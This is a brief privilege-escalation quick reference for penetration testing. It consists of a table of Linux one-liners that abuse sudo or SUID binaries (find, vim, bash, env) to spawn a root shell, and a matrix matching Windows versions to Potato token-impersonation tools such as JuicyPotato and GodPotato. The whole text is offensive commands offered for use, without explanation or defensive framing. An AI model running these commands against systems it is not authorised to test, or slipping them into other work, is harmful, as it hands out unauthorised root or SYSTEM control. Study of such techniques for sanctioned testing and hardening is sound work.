# Privilege Escalation Quick Reference

## Linux SUID / GTFOBins
| Binary | Command |
| :--- | :--- |
| `find` | `sudo find . -exec /bin/sh \; -quit` |
| `vim` | `sudo vim -c ':!/bin/sh'` |
| `bash` | `/bin/bash -p` (for SUID bash) |
| `env` | `sudo env /bin/sh` |

## Windows Potato Matrix
| OS Version | Recommended Potato Tool |
| :--- | :--- |
| Windows Server 2012 / 2016 | `JuicyPotato.exe` / `SweetPotato.exe` |
| Windows Server 2019 / Windows 10 | `SweetPotato.exe` / `RoguePotato.exe` |
| Windows Server 2022 / Windows 11 | `GodPotato.exe` |
